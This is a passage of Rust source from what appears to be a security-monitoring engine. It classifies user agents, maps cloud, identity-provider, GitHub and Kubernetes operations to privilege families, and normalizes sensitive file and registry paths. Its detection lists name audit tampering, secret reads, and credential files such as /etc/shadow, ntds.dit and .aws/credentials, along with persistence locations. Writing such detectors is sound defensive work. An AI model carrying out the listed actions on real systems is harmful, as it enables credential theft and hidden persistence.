    if lower.contains("terraform/") || lower.contains("opentofu/") {
        return "sdk:terraform";
    }
    if lower.contains("kubectl/") || lower.contains("client-go/") {
        return "sdk:kubectl";
    }
    if lower.contains("docker/") || lower.contains("containerd/") {
        return "sdk:docker";
    }
    if lower.contains("okta-sdk") {
        return "sdk:okta-sdk";
    }
    if lower.contains("go-http-client") {
        return "sdk:go-http";
    }
    if lower.contains("okhttp/") {
        return "sdk:okhttp";
    }
    if lower.contains("java/") || lower.contains("apache-httpclient") {
        return "sdk:java-http";
    }

    // 3. Scripting & HTTP libraries.
    if lower.contains("python-requests") {
        return "script:python-requests";
    }
    if lower.contains("python-urllib") || lower.contains("urllib3") {
        return "script:python-urllib";
    }
    if lower.contains("python-httpx") || lower.contains("httpx/") {
        return "script:python-httpx";
    }
    if lower.contains("aiohttp/") {
        return "script:aiohttp";
    }
    if lower.contains("axios/") {
        return "script:axios";
    }
    if lower.contains("node-fetch") || lower.contains("undici") {
        return "script:node-fetch";
    }
    if lower.contains("powershell") {
        return "script:powershell";
    }

    // 4. CLI tools.
    if lower.contains("curl/") || lower == "curl" {
        return "cli:curl";
    }
    if lower.contains("wget/") || lower == "wget" {
        return "cli:wget";
    }
    if lower.contains("httpie/") {
        return "cli:httpie";
    }
    if lower.contains("git/") {
        return "cli:git";
    }
    if lower.contains("openssh") {
        return "cli:openssh";
    }

    // 5. Known bots / crawlers.
    if lower.contains("googlebot") {
        return "bot:googlebot";
    }
    if lower.contains("bingbot") {
        return "bot:bingbot";
    }
    if lower.contains("gptbot") {
        return "bot:gptbot";
    }
    if lower.contains("claudebot") {
        return "bot:claudebot";
    }
    if lower.contains("bot") || lower.contains("crawler") || lower.contains("spider") {
        return "bot:generic";
    }

    // 6. Browsers (order matters: Edge/Opera include Chrome+Safari; Chrome includes Safari).
    if lower.contains("edg/") || lower.contains("edge/") {
        return "browser:edge";
    }
    if lower.contains("opr/") || lower.contains("opera") {
        return "browser:opera";
    }
    if lower.contains("firefox/") || lower.contains("fxios/") {
        return "browser:firefox";
    }
    if lower.contains("chrome/") || lower.contains("crios/") || lower.contains("chromium/") {
        return "browser:chrome";
    }
    if lower.contains("safari/") {
        return "browser:safari";
    }
    if lower.contains("trident/") || lower.contains("msie ") {
        return "browser:ie";
    }

    "other"
}

// =============================================================================
// Operation Families & Curated Privileged Operations Table
// =============================================================================

/// Curated privileged operation families across AWS, Azure, GCP, Okta, Entra ID,
/// GitHub, and Kubernetes.
const PRIVILEGED_FAMILIES: &[&str] = &[
    "iam:policy_write",
    "iam:trust_policy_write",
    "iam:credential_create",
    "iam:mfa_change",
    "iam:oauth_grant",
    "iam:role_assignment",
    "iam:role_assume",
    "secret:read",
    "audit:tamper",
    "compute:exec",
    "network:exposure",
    "scm:protection_change",
];

/// Strip an optional `<service>:` prefix (e.g. `iam:PassRole` → `passrole`,
/// `ssm:GetParameter` → `getparameter`) while leaving dotted/slashed Okta,
/// Azure, GCP, and Kubernetes operation identifiers intact.
fn strip_service_prefix(lower_op: &str) -> &str {
    match lower_op.split_once(':') {
        Some((svc, action))
            if !svc.is_empty()
                && !action.is_empty()
                && svc
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_'))
                && !action.contains(':') =>
        {
            action
        }
        _ => lower_op,
    }
}

/// Map a cloud, IdP, SCM, or Kubernetes API operation name onto a canonical
/// operation family across AWS, Azure, GCP, Okta, Entra ID, GitHub, and k8s.
pub fn operation_family(provider_or_source: Option<&str>, operation: &str) -> String {
    let raw = operation.trim().trim_end_matches('.');
    if raw.is_empty() {
        return "unknown".to_string();
    }
    let lower = raw.to_ascii_lowercase();
    let op = strip_service_prefix(&lower);
    let provider = provider_or_source
        .map(|p| p.trim().to_ascii_lowercase())
        .unwrap_or_default();

    // Exact/curated classification across all 7 ecosystems.
    if let Some(family) = classify_curated_operation(&provider, &lower, op) {
        return family.to_string();
    }

    // Generic non-privileged family fallbacks.
    if op.contains("login")
        || op.contains("logon")
        || op.contains("signin")
        || op.contains("sign_in")
        || op.contains("authenticate")
        || op.contains("user.session.start")
    {
        return "auth:login".to_string();
    }
    if op.starts_with("get")
        || op.starts_with("list")
        || op.starts_with("describe")
        || op.ends_with(".get")
        || op.ends_with(".list")
        || op.ends_with("/read")
    {
        return "data:read".to_string();
    }
    if op.starts_with("put")
        || op.starts_with("create")
        || op.starts_with("update")
        || op.starts_with("delete")
        || op.ends_with("/write")
        || op.ends_with("/delete")
    {
        return "data:write".to_string();
    }

    let norm: String = truncate_utf8(&lower, 64)
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | ':' | '.' | '/'))
        .collect();
    if norm.is_empty() {
        "unknown".to_string()
    } else {
        format!("other:{norm}")
    }
}

/// Full-operation (`<service>:<op>`) curated privileged tokens recognized
/// identically by Rust [`is_privileged_operation_ascii`] and the `baseline_correlator`
/// transactional episode merge (`P1-2`, `NAN-6184`).
pub const PRIVILEGED_OP_FULL_EXACT: &[&str] = &["eks:gettoken", "eks:describecluster"];

/// Canonical curated privileged operation tokens (after ASCII-only
/// `<service>:` prefix stripping) recognized identically by Rust
/// [`is_privileged_operation_ascii`] and the `baseline_correlator` transactional episode merge (`P1-2`).
pub const PRIVILEGED_OP_EXACT: &[&str] = &[
    // 1. Audit / security-control & KMS key-lifecycle tampering
    "stoplogging",
    "deletetrail",
    "updatetrail",
    "puteventselectors",
    "deleteflowlogs",
    "deletedetector",
    "disassociatemembers",
    "disassociatefrommasteraccount",
    "disableorganizationadminaccount",
    "disablekey",
    "schedulekeydeletion",
    "delete diagnostic setting",
    "microsoft.insights/diagnosticsettings/delete",
    "system.log_streaming.deactivate",
    "audit.policy.delete",
    // 2. Trust policy / federation modification
    "updateassumerolepolicy",
    "createopenidconnectprovider",
    "updatesamlprovider",
    "createsamlprovider",
    "add federated identity credential",
    "update domain",
    "set federation settings on domain",
    "system.idp.lifecycle.create",
    "system.idp.lifecycle.activate",
    "createworkloadidentitypoolprovider",
    // 3. IAM Policy, KMS Policy/Grant, IdP Policy Rule & RBAC writes
    "attachrolepolicy",
    "attachuserpolicy",
    "attachgrouppolicy",
    "putrolepolicy",
    "putuserpolicy",
    "putgrouppolicy",
    "createpolicy",
    "createpolicyversion",
    "setdefaultpolicyversion",
    "putrolepermissionsboundary",
    "deleterolepermissionsboundary",
    "putkeypolicy",
    "creategrant",
    "policy.rule.update",
    "microsoft.authorization/roleassignments/write",
    "microsoft.authorization/roledefinitions/write",
    "microsoft.authorization/elevateaccess/action",
    "setiampolicy",
    "clusterrolebindings.create",
    "clusterrolebindings.update",
    "clusterrolebindings.patch",
    "clusterrolebindings/create",
    "clusterrolebindings/update",
    "clusterrolebindings/patch",
    "rolebindings.create",
    "rolebindings.update",
    "rolebindings.patch",
    "rolebindings/create",
    "rolebindings/update",
    "rolebindings/patch",
    "clusterroles.create",
    "clusterroles.update",
    "clusterroles.patch",
    "clusterroles/create",
    "clusterroles/update",
    "clusterroles/patch",
    // 4. Credential / Access Key / Token creation & dormant account reactivation
    "createaccesskey",
    "createloginprofile",
    "updateloginprofile",
    "createuser",
    "getfederationtoken",
    "createserviceaccountkey",
    "signjwt",
    "signblob",
    "generateaccesstoken",
    "add application password",
    "add service principal credentials",
    "update application - certificates and secrets management",
    "update application \u{2013} certificates and secrets management",
    "system.api_token.create",
    "api_token.create",
    "user.lifecycle.unsuspend",
    "user.unsuspend",
    "unsuspend_user",
    "personal_access_token.create",
    "personal_access_token.created",
    "personal_access_token.access_granted",
    "personal_access_token.credential_regenerated",
    "personal_access_token.request_approved",
    "reset user password",
    "set force change user password",
    "user.account.reset_password",
    "user.password_reset",
    "change_password_on_next_login",
    "oauth_authorization.create",
    "public_key.create",
    "deploy_key.create",
    "serviceaccounts/token.create",
    "tokenrequests.create",
    "gettoken",
    // 5. MFA disable / enroll / reset & Conditional Access tampering
    "deactivatemfadevice",
    "deletevirtualmfadevice",
    "enablemfadevice",
    "createvirtualmfadevice",
    "user.mfa.factor.deactivate",
    "mfa.factor.deactivate",
    "user.mfa.factor.reset",
    "mfa.factor.reset",
    "user.mfa.factor.reset_all",
    "user.mfa.factor.activate",
    "user.mfa.factor.suspend",
    "policy.lifecycle.deactivate",
    "policy.rule.deactivate",
    "user deleted strong authentication method",
    "disable strong authentication",
    "enable strong authentication",
    "admin registered security info",
    "user registered security info",
    "update conditional access policy",
    "delete conditional access policy",
    "two_factor_authentication.disable",
    "two_factor_authentication.disabled",
    "two_factor_authentication.enabled",
    "turn_off_2_step_verification",
    "unenroll_user_from_strong_auth",
    "enroll_user_in_strong_auth",
    "org.disable_two_factor_requirement",
    // 6. OAuth app grants & high-privilege app consent
    "consent to application",
    "add delegated permission grant",
    "add app role assignment to service principal",
    "add oauth2permissiongrant",
    "app.oauth2.as.consent.grant",
    "app.oauth2.consent.grant",
    "oauth.consent_grant",
    "application.oauth2.grant",
    "application.grant_permission",
    "application.lifecycle.create",
    "createoauthclient",
    "oauth_application.create",
    "integration_installation.create",
    "integration_installation.repositories_added",
    // 7. Admin role membership, role delegation & group elevation
    "add member to role",
    "add eligible member to role",
    "activate eligible role",
    "add member to group",
    "group.user_membership.add",
    "group.privilege.grant",
    "user.account.privilege.grant",
    "grant_admin_privilege",
    "grant_delegated_admin_privileges",
    "addusertogroup",
    "passrole",
    "special_privileges_assigned",
    "org.add_member",
    "org.update_member",
    "org.add_outside_collaborator",
    // 8. Secret / KMS decrypt / credential store reads
    "getsecretvalue",
    "batchgetsecretvalue",
    "decrypt",
    "getpassworddata",
    "secretget",
    "secretlist",
    "keyunwrap",
    "accesssecretversion",
    "secrets.get",
    "secrets.list",
    "secrets.watch",
    "secrets/get",
    "secrets/list",
    "secrets/watch",
    "org.secret_read",
    "repo.actions_secret_update",
    "org.actions_secret_update",
    // 9. Remote execution / container exec
    "sendcommand",
    "startsession",
    "pods/exec",
    "pods/exec.create",
    "pods/attach",
    "pods/attach.create",
    "pods/portforward",
    "pods/portforward.create",
    "pods/ephemeralcontainers.update",
    "daemonsets/create",
    "daemonsets.create",
    "microsoft.compute/virtualmachines/runcommand/action",
    "runcommand",
    // 10. Public network / storage / snapshot / repository exposure
    "authorizesecuritygroupingress",
    "putbucketpublicaccessblock",
    "deletebucketpublicaccessblock",
    "deletepublicaccessblock",
    "putaccountpublicaccessblock",
    "deleteaccountpublicaccessblock",
    "putbucketpolicy",
    "deletebucketpolicy",
    "putbucketacl",
    "modifysnapshotattribute",
    "modifyimageattribute",
    "modifydbsnapshotattribute",
    "modifydbclustersnapshotattribute",
    "microsoft.network/networksecuritygroups/securityrules/write",
    "firewalls.insert",
    "firewalls.patch",
    "repo.access",
    "repo.change_visibility",
    // 11. SCM branch protection / workflow supply-chain changes
    "protected_branch.destroy",
    "protected_branch.update",
    "protected_branch.dismiss_stale_reviews",
    "org.update_default_repository_permission",
    "environment.update_protection_rules",
    "workflows.approve_workflow_run",
    "workflows.modify",
    "workflows.create",
    "workflows.update",
    // 12. Lateral IAM role assumption & service account impersonation
    "assumerole",
    "impersonateserviceaccount",
];

/// Canonical curated privileged operation tail tokens (after splitting on
/// `.` or `/`) recognized identically by Rust [`is_privileged_operation_ascii`]
/// and the `baseline_correlator` transactional episode merge (`P1-2`).
pub const PRIVILEGED_OP_TAIL: &[&str] = &[
    // 1. Audit / KMS
    "deletesink",
    "updatesink",
    "stoplogging",
    "deletetrail",
    "deleteflowlogs",
    "disablekey",
    "schedulekeydeletion",
    // 2. Trust policy
    "updateassumerolepolicy",
    "createworkloadidentitypoolprovider",
    // 3. IAM policy
    "setiampolicy",
    "createrole",
    "updaterole",
    "attachrolepolicy",
    "putrolepolicy",
    "putkeypolicy",
    "creategrant",
    // 4. Credentials
    "createaccesskey",
    "createserviceaccountkey",
    "signjwt",
    "generateaccesstoken",
    "gettoken",
    // 7. Role delegation
    "passrole",
    "addusertogroup",
    // 8. Secret reads
    "accesssecretversion",
    "getsecretvalue",
    "batchgetsecretvalue",
    "decrypt",
    // 10. Public exposure
    "authorizesecuritygroupingress",
    "putbucketpolicy",
    "deletebucketpolicy",
    "deletepublicaccessblock",
    "deletebucketpublicaccessblock",
    "modifysnapshotattribute",
    "modifyimageattribute",
    "modifydbsnapshotattribute",
    "modifydbclustersnapshotattribute",
    // 12. Impersonation
    "impersonateserviceaccount",
];

#[inline]
fn trim_ascii_ws_canon(s: &str) -> &str {
    s.trim_matches(|c: char| matches!(c, ' ' | '\t' | '\r' | '\n'))
}

/// Pure ASCII-whitespace, ASCII-case-folding privileged operation predicate
/// (`provider = None`), used directly by the `baseline_correlator` transactional
/// episode merge for `sequence.rare_op_transition` destination ranking (`P1-2`, `NAN-6184`).
pub fn is_privileged_operation_ascii(operation: &str) -> bool {
    let raw = trim_ascii_ws_canon(operation).trim_end_matches('.');
    if raw.is_empty() {
        return false;
    }
    let full_lower = raw.to_ascii_lowercase();
    let op = strip_service_prefix(&full_lower);
    let tail = op.rsplit(['.', '/']).next().unwrap_or(op);
    if PRIVILEGED_OP_FULL_EXACT.contains(&full_lower.as_str())
        || PRIVILEGED_OP_EXACT.contains(&op)
        || PRIVILEGED_OP_TAIL.contains(&tail)
    {
        return true;
    }
    (op.starts_with("pods/create:")
        || op.starts_with("pods.create:")
        || op.starts_with("create pods:"))
        && (op.contains("privileged") || op.contains("hostpath"))
}

/// True when `operation` is a curated privileged/capability-expanding operation
/// across AWS, Azure, GCP, Okta, Entra ID, GitHub, or Kubernetes.
///
/// Privileged operations are scored in their own dedicated lane and NEVER
/// discounted by exploratory novelty propensity. Bare `ssm:GetParameter` /
/// `GetParameters` / `GetParametersByPath` default to non-privileged `data:read`
/// so routine application config reads do not flood `PrivilegedNoveltyBudget`;
/// use [`is_privileged_ssm_parameter_read`] when `WithDecryption=true` or
/// secret-path context is available.
pub fn is_privileged_operation(provider_or_source: Option<&str>, operation: &str) -> bool {
    let fam = operation_family(provider_or_source, operation);
    PRIVILEGED_FAMILIES.contains(&fam.as_str())
}

/// Parameter-aware privilege check for AWS SSM Parameter Store reads.
///
/// Bare `ssm:GetParameter` / `GetParameters` / `GetParametersByPath` are
/// non-privileged by default, but escalate to privileged `secret:read` when
/// `with_decryption` is true (SecureString KMS decrypt) or the parameter path
/// targets a secret/credential namespace.
pub fn is_privileged_ssm_parameter_read(
    operation: &str,
    with_decryption: bool,
    resource_path: Option<&str>,
) -> bool {
    let lower = operation.trim().to_ascii_lowercase();
    let op = strip_service_prefix(&lower);
    if !matches!(op, "getparameter" | "getparameters" | "getparametersbypath") {
        return false;
    }
    if with_decryption {
        return true;
    }
    resource_path.is_some_and(|path| {
        let p = path.trim().to_ascii_lowercase();
        const SECRET_MARKERS: &[&str] = &[
            "secret",
            "password",
            "passwd",
            "credential",
            "apikey",
            "api_key",
            "api-key",
            "private_key",
            "private-key",
            "token",
        ];
        SECRET_MARKERS.iter().any(|m| p.contains(m))
    })
}

/// Parameter-aware privilege check for Kubernetes `pods/create` operations.
///
/// Ordinary pod creation is non-privileged, but escalates to privileged `compute:exec`
/// when the request payload specifies `privileged: true`, `hostPath`, `hostPID`, or
/// `hostNetwork` (or when `operation` carries an explicit `:privileged` / `:hostpath` tag).
pub fn is_privileged_k8s_pod_create(operation: &str, request_context: Option<&str>) -> bool {
    let lower = operation.trim().trim_end_matches('.').to_ascii_lowercase();
    let op = strip_service_prefix(&lower);
    let is_pod_create = op == "pods/create"
        || op == "pods.create"
        || op == "create pods"
        || op.starts_with("pods/create:")
        || op.starts_with("pods.create:")
        || op.starts_with("create pods:");
    if !is_pod_create {
        return false;
    }
    if op.contains("privileged") || op.contains("hostpath") {
        return true;
    }
    request_context.is_some_and(|ctx| {
        let c = ctx.to_ascii_lowercase();
        c.contains("\"privileged\":true")
            || c.contains("\"privileged\": true")
            || c.contains("privileged=true")
            || c.contains("hostpath")
            || c.contains("\"hostpid\":true")
            || c.contains("\"hostpid\": true")
            || c.contains("\"hostnetwork\":true")
            || c.contains("\"hostnetwork\": true")
    })
}

/// Deterministically collapse a device/workstation/server hostname into its
/// structural corporate naming template (pure math — zero hardcoded prefixes):
/// - `WS-FIN-412.corp.local` -> `ws-<A>-<N>`
/// - `LT-ENG-020` -> `lt-<A>-<N>`
/// - `SRV-DC01` -> `srv-<A><N>`
/// - `APP-LNX-050` -> `app-<A>-<N>`
/// - `MAC-JSMITH` -> `mac-<A>`
/// - `DESKTOP-A9F2X1` -> `desktop-<HEX>`
/// - `zzblah`, `kali`, `pentest` -> `single:<A>`
pub fn canonicalize_hostname_shape(hostname: &str) -> String {
    let cleaned: String = hostname
        .trim()
        .trim_matches(|c| c == '"' || c == '\'')
        .trim_end_matches('.')
        .chars()
        .filter(|c| !c.is_control())
        .map(|c| c.to_ascii_lowercase())
        .collect();
    let lower = cleaned.trim();
    if lower.is_empty() || is_placeholder(lower) {
        return String::new();
    }
    if lower.parse::<std::net::IpAddr>().is_ok() {
        return String::new();
    }
    let label = lower.split('.').next().unwrap_or(lower).trim();
    if label.is_empty() || is_placeholder(label) {
        return String::new();
    }

    fn classify_seg(seg: &str) -> &'static str {
        let b = seg.as_bytes();
        if b.is_empty() {
            return "";
        }
        if b.iter().all(u8::is_ascii_digit) {
            return "<N>";
        }
        if b.iter().all(u8::is_ascii_alphabetic) {
            return "<A>";
        }
        let mut idx = 0usize;
        while idx < b.len() && b[idx].is_ascii_alphabetic() {
            idx += 1;
        }
        if idx > 0 && idx < b.len() && b[idx..].iter().all(u8::is_ascii_digit) {
            return "<A><N>";
        }
        if b.iter().all(u8::is_ascii_alphanumeric) {
            return "<HEX>";
        }
        "<X>"
    }

    if !label.contains('-') && !label.contains('_') {
        return format!("single:{}", classify_seg(label));
    }

    let mut out = String::with_capacity(label.len().min(64));
    let mut part_idx = 0usize;
    let mut seg_start = 0usize;
    let bytes = label.as_bytes();
    while seg_start <= bytes.len() {
        let mut seg_end = seg_start;
        while seg_end < bytes.len() && bytes[seg_end] != b'-' && bytes[seg_end] != b'_' {
            seg_end += 1;
        }
        let seg = &label[seg_start..seg_end];
        if !seg.is_empty() {
            if part_idx > 0 {
                out.push('-');
            }
            if part_idx == 0
                && (1..=12).contains(&seg.len())
                && seg.bytes().all(|b| b.is_ascii_alphabetic())
            {
                out.push_str(seg);
            } else {
                out.push_str(classify_seg(seg));
            }
            part_idx += 1;
            if part_idx >= 6 {
                break;
            }
        }
        if seg_end >= bytes.len() {
            break;
        }
        seg_start = seg_end + 1;
    }
    truncate_utf8(&out, 64).to_string()
}

/// Normalize an AD / Entra / K8s / GitHub / Linux group or role name and return `Some(norm)`
/// when it matches a curated privileged administrative group.
pub fn normalize_privileged_group_name(raw: &str) -> Option<String> {
    let trimmed = raw.trim().trim_matches(|c| c == '"' || c == '\'').trim();
    if trimmed.is_empty() {
        return None;
    }
    let lower = trimmed.to_ascii_lowercase();
    // Unwrap LDAP DN (`cn=domain admins,cn=users,dc=corp,dc=local` -> `domain admins`).
    let unwrapped = if let Some(rest) = lower.strip_prefix("cn=") {
        rest.split(',').next().unwrap_or(rest).trim()
    } else {
        lower.as_str()
    };
    // Strip optional `DOMAIN\` prefix (`corp\domain admins` -> `domain admins`).
    let norm = unwrapped.rsplit('\\').next().unwrap_or(unwrapped).trim();
    if norm.is_empty() {
        return None;
    }
    let is_priv = matches!(
        norm,
        "domain admins"
            | "enterprise admins"
            | "schema admins"
            | "administrators"
            | "global administrator"
            | "global administrators"
            | "privileged role administrator"
            | "privileged role administrators"
            | "cluster-admin"
            | "organization owners"
            | "sudoers"
            | "wheel"
    ) || norm.contains("domain admins")
        || norm.contains("enterprise admins")
        || norm.contains("schema admins")
        || norm.contains("global administrator")
        || norm.contains("privileged role administrator")
        || norm.contains("cluster-admin")
        || norm.contains("organization owners");
    is_priv.then(|| truncate_utf8(norm, 128).to_string())
}

fn matches_windows_config_hive(slash: &str, hive: &str) -> bool {
    // Match `.../system32/config/<hive>` or leading `system32/config/<hive>` ONLY when `<hive>`
    // ends at end-of-string, `.` (`.log`, `.log1`, `.sav`), or ASCII whitespace — NEVER matching
    // directory/prefix collisions such as `.../system32/config/systemprofile/...`!
    const PREFIX: &str = "system32/config/";
    let mut search_from = 0usize;
    while let Some(rel_idx) = slash[search_from..].find(PREFIX) {
        let start = search_from + rel_idx;
        let left_ok = start == 0 || slash.as_bytes()[start - 1] == b'/';
        let after_prefix = start + PREFIX.len();
        if left_ok && slash[after_prefix..].starts_with(hive) {
            let after_hive = after_prefix + hive.len();
            let right_ok = match slash.as_bytes().get(after_hive).copied() {
                None => true,
                Some(b'.') => true,
                Some(b) if b.is_ascii_whitespace() => true,
                Some(_) => false,
            };
            if right_ok {
                return true;
            }
        }
        search_from = after_prefix;
    }
    false
}

/// Match and normalize high-sensitivity credential / secret / persistence file paths
/// across Linux, Kubernetes, Windows, and cloud CLI credential stores.
pub fn normalize_sensitive_file_path(raw_path: &str) -> Option<String> {
    let trimmed = raw_path.trim().trim_matches(|c| c == '"' || c == '\'').trim();
    if trimmed.is_empty() {
        return None;
    }
    let lower: String = trimmed
        .chars()
        .filter(|c| !c.is_control())
        .map(|c| c.to_ascii_lowercase())
        .collect();
    let slash = lower.replace('\\', "/");

    if slash == "/etc/shadow" || slash.ends_with("/etc/shadow") {
        return Some("/etc/shadow".to_string());
    }
    if slash == "/etc/sudoers" || slash.ends_with("/etc/sudoers") {
        return Some("/etc/sudoers".to_string());
    }
    if let Some(idx) = slash.find("/etc/sudoers.d/") {
        let rest = &slash[idx + "/etc/sudoers.d/".len()..];
        let name = rest.split('/').next().unwrap_or("");
        if !name.is_empty() {
            return Some(format!("/etc/sudoers.d/{}", truncate_utf8(name, 64)));
        }
    }
    if slash.contains("/var/run/secrets/kubernetes.io/serviceaccount/token") {
        return Some("/var/run/secrets/kubernetes.io/serviceaccount/token".to_string());
    }
    if slash == "ntds.dit" || slash.ends_with("/ntds.dit") {
        return Some("ntds.dit".to_string());
    }
    if matches_windows_config_hive(&slash, "sam") {
        return Some(r"\system32\config\sam".to_string());
    }
    if matches_windows_config_hive(&slash, "system") {
        return Some(r"\system32\config\system".to_string());
    }
    if matches_windows_config_hive(&slash, "security") {
        return Some(r"\system32\config\security".to_string());
    }
    if slash.contains(".ssh/authorized_keys") {
        return Some(".ssh/authorized_keys".to_string());
    }
    if let Some(idx) = slash.find(".ssh/id_") {
        let tail = &slash[idx..];
        let base = tail.split('/').take(2).collect::<Vec<_>>().join("/");
        return Some(truncate_utf8(&base, 64).to_string());
    }
    if slash.contains(".aws/credentials") {
        return Some(".aws/credentials".to_string());
    }
    if slash.contains(".kube/config") {
        return Some(".kube/config".to_string());
    }
    if let Some(idx) = slash.find("/etc/cron.d/") {
        let rest = &slash[idx + "/etc/cron.d/".len()..];
        let name = rest.split('/').next().unwrap_or("");
        if !name.is_empty() {
            return Some(format!("/etc/cron.d/{}", truncate_utf8(name, 64)));
        }
    }
    if slash == "/etc/crontab" || slash.ends_with("/etc/crontab") {
        return Some("/etc/crontab".to_string());
    }
    if let Some(idx) = slash.find("/var/spool/cron/") {
        let rest = slash[idx + "/var/spool/cron/".len()..].trim_end_matches('/');
        let name = rest.rsplit('/').next().unwrap_or("");
        if !name.is_empty() {
            return Some(format!("/var/spool/cron/{}", truncate_utf8(name, 64)));
        }
    }
    if let Some(idx) = slash.find("/etc/systemd/system/") {
        let rest = &slash[idx + "/etc/systemd/system/".len()..];
        let name = rest.split('/').next().unwrap_or("");
        if !name.is_empty() {
            return Some(format!("/etc/systemd/system/{}", truncate_utf8(name, 64)));
        }
    }
    for sysd_prefix in ["/usr/lib/systemd/system/", "/lib/systemd/system/"] {
        if let Some(idx) = slash.find(sysd_prefix) {
            let rest = &slash[idx + sysd_prefix.len()..];
            let name = rest.split('/').next().unwrap_or("");
            if !name.is_empty() {
                return Some(format!(
                    "/usr/lib/systemd/system/{}",
                    truncate_utf8(name, 64)
                ));
            }
        }
    }
    if let Some(idx) = slash.find("/.config/systemd/user/") {
        let rest = &slash[idx + "/.config/systemd/user/".len()..];
        let name = rest.split('/').next().unwrap_or("");
        if !name.is_empty() {
            return Some(format!(
                "/.config/systemd/user/{}",
                truncate_utf8(name, 64)
            ));
        }
    }
    if slash == "/etc/ld.so.preload" || slash.ends_with("/etc/ld.so.preload") {
        return Some("/etc/ld.so.preload".to_string());
    }
    if let Some(idx) = slash.find("/etc/pam.d/") {
        let rest = &slash[idx + "/etc/pam.d/".len()..];
        let name = rest.split('/').next().unwrap_or("");
        if !name.is_empty() {
            return Some(format!("/etc/pam.d/{}", truncate_utf8(name, 64)));
        }
    }
    if slash == "/etc/profile" || slash.ends_with("/etc/profile") {
        return Some("/etc/profile".to_string());
    }
    if let Some(idx) = slash.find("/etc/profile.d/") {
        let rest = &slash[idx + "/etc/profile.d/".len()..];
        let name = rest.split('/').next().unwrap_or("");
        if !name.is_empty() {
            return Some(format!("/etc/profile.d/{}", truncate_utf8(name, 64)));
        }
    }
    for rc_file in ["/.bashrc", "/.zshrc", "/.bash_profile"] {
        if slash.ends_with(rc_file) {
            return Some(rc_file.trim_start_matches('/').to_string());
        }
    }
    if let Some(idx) = slash.find("/library/launchagents/") {
        let rest = &slash[idx + "/library/launchagents/".len()..];
        let name = rest.split('/').next().unwrap_or("");
        if !name.is_empty() {
            return Some(format!(
                "/library/launchagents/{}",
                truncate_utf8(name, 64)
            ));
        }
    }
    if let Some(idx) = slash.find("/library/launchdaemons/") {
        let rest = &slash[idx + "/library/launchdaemons/".len()..];
        let name = rest.split('/').next().unwrap_or("");
        if !name.is_empty() {
            return Some(format!(
                "/library/launchdaemons/{}",
                truncate_utf8(name, 64)
            ));
        }
    }
    if let Some(idx) = slash.find("/start menu/programs/startup/") {
        let rest = &slash[idx + "/start menu/programs/startup/".len()..];
        let name = rest.split('/').next().unwrap_or("");
        if !name.is_empty() {
            return Some(format!(r"\startup\{}", truncate_utf8(name, 64)));
        }
    }
    None
}

/// Match and normalize Windows Registry persistence paths (`Run`, `RunOnce`, `Services`,
/// `Image File Execution Options`, `Winlogon`, `AppInit_DLLs`).
pub fn normalize_registry_persistence_key(raw_key: &str) -> Option<String> {
    let trimmed = raw_key.trim().trim_matches(|c| c == '"' || c == '\'').trim();
    if trimmed.is_empty() {
        return None;
    }
    let norm: String = trimmed
        .chars()
        .filter(|c| !c.is_control())
        .map(|c| {
            let lc = c.to_ascii_lowercase();
            if lc == '/' { '\\' } else { lc }
        })
        .collect();

    for marker in [
        r"\currentversion\runonce\",
        r"\currentversion\run\",
        r"\currentcontrolset\services\",
        r"\image file execution options\",
        r"\winlogon\",
        r"\appinit_dlls\",
    ] {
        if let Some(idx) = norm.find(marker) {
            let after = &norm[idx + marker.len()..];
            let first = after.split('\\').next().unwrap_or("").trim();
            if first.is_empty() {
                return Some(marker.trim_end_matches('\\').to_string());
            }
            return Some(format!("{marker}{}", truncate_utf8(first, 64)));
        }
    }
    for exact_tail in [
        r"\currentversion\runonce",
        r"\currentversion\run",
        r"\winlogon",
        r"\appinit_dlls",
    ] {
        if norm.ends_with(exact_tail) {
            return Some(exact_tail.to_string());
        }
    }
    None
}

// =============================================================================
// Dynamic Baselines Engine v2 Normalizers (NAN-6147)
// =============================================================================

/// Maximum canonical byte length emitted by Engine v2 normalizers.
const MAX_NORMALIZED_VALUE_BYTES: usize = 512;

/// Canonicalize cloud IAM principals consistently across AWS, GCP, and Azure/Entra ID:
/// - **AWS STS / IAM ARNs**:
///   - `arn:aws*:sts::<acct>:assumed-role/<role>/<ephemeral-session>` -> `<role>`
///   - `arn:aws*:sts::<acct>:assumed-role/<role>/<human-or-email-session>` -> `<role>/<session>`
///   - `arn:aws*:iam::<acct>:user/[path/]<user>` -> `<user>`
///   - `arn:aws*:iam::<acct>:role/[path/]<role>` -> `<role>`
///   - `arn:aws*:iam::<acct>:root` -> `root:<acct>` (or `root` if account empty)
///   - `arn:aws*:sts::<acct>:federated-user/<user>` -> `<user>`
/// - **GCP IAM / Service Accounts / Workload Identity**:
///   - Strips `serviceAccount:`, `user:`, `group:`, `deleted:serviceAccount:` prefixes
///   - Canonicalizes `principal://iam.googleapis.com/.../workloadIdentityPools/<pool>/subject/<sub>`
///     (and `principalSet://...`) into `gcp-wif:<pool>/<sub>`
///   - Normalizes GCP service accounts (`<name>@<proj>.iam.gserviceaccount.com` and
///     `<num>-compute@developer.gserviceaccount.com`) consistently lowercased without prefix
/// - **Azure / Entra ID**:
///   - Strips `aad:`, `azuread:`, `entra:`, `upn:`, `oid:`, `spn:`, `app:` prefixes
///   - Unwraps braced principal GUIDs (`{xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx}` -> lowercase GUID)
///   - Normalizes UPNs / guest UPNs (`alice@contoso.com`, `alice_ext#ext#@tenant.onmicrosoft.com`)
///
/// Rejects empty, whitespace-only, control-only, and placeholder values (`unknown`, `none`, `-`).
pub fn normalize_cloud_principal(raw: &str) -> Option<String> {
    let trimmed = raw
        .trim()
        .trim_matches(|c| matches!(c, '"' | '\'' | '<' | '>'))
        .trim();
    if trimmed.is_empty() {
        return None;
    }
    let cleaned: String = trimmed.chars().filter(|c| !c.is_control()).collect();
    let lower = cleaned.trim().to_ascii_lowercase();
    if is_placeholder(&lower) {
        return None;
    }

    // 1. AWS root ARN (`arn:aws*:iam::<acct>:root`) + standard AWS STS/IAM ARNs.
    if lower.starts_with("arn:aws") {
        let mut parts = lower.splitn(6, ':');
        let arn = parts.next();
        let partition = parts.next();
        let service = parts.next();
        let _region = parts.next();
        let account = parts.next();
        let resource = parts.next();
        if arn == Some("arn")
            && partition.is_some_and(|p| p.starts_with("aws"))
            && service == Some("iam")
            && resource == Some("root")
        {
            let acct = account.unwrap_or("").trim();
